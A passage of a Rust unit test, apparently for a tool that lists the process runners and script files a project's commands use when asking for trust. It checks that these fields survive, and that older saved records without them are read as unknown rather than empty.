            folder: root.join("svc"),
            definition: Ok(None),
        }];
        let c = content_of(&yml.processes, &stacks, &scripts);
        let runners = c.stacks.expect("the runners are kept");
        assert_eq!(runners.len(), 1);
        assert_eq!(
            (runners[0].name.as_str(), runners[0].state.as_str()),
            ("stack", "none")
        );
        assert_eq!(
            c.files.expect("the files are kept"),
            [ListedFiles {
                what: "Files the commands run".to_owned(),
                part_of_trust: true,
                files: vec!["scripts/up.js".to_owned()],
            }]
        );
        // A record kept before these were is read as not knowing them,
        // never as an empty list (which would name everything as added).
        let old: PromptContent = serde_json::from_str(r#"{"commands":[]}"#).unwrap();
        assert_eq!((old.stacks, old.files), (None, None));
    }
}
